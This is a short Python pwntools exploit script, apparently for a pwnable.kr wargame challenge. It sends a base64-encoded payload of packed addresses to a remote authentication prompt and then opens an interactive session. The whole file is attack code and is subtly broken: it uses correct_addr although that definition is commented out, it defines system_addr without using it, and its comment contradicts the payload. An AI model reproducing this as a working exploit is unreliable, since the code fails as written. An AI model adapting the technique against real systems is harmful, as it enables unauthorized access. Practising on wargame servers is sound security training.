from pwn import *
import base64 , struct

input_addr = 0x811eb40
#correct_addr = 0x0804940c
system_addr = 0x08049284


payload = p32(0xdeadbeef) + p32(correct_addr) + p32(input_addr) # we don't need the deadbeef check if we directly jumping to system() inside correct() function
encoded_payload = base64.b64encode(payload)

r = remote("pwnable.kr",10019)
banner = r.recvuntil(b'Authenticate :')
print(banner)
print(f"Raw payload: {payload}")
print(f"sending payload: {encoded_payload}")
r.send(encoded_payload+b'\n')

r.interactive()
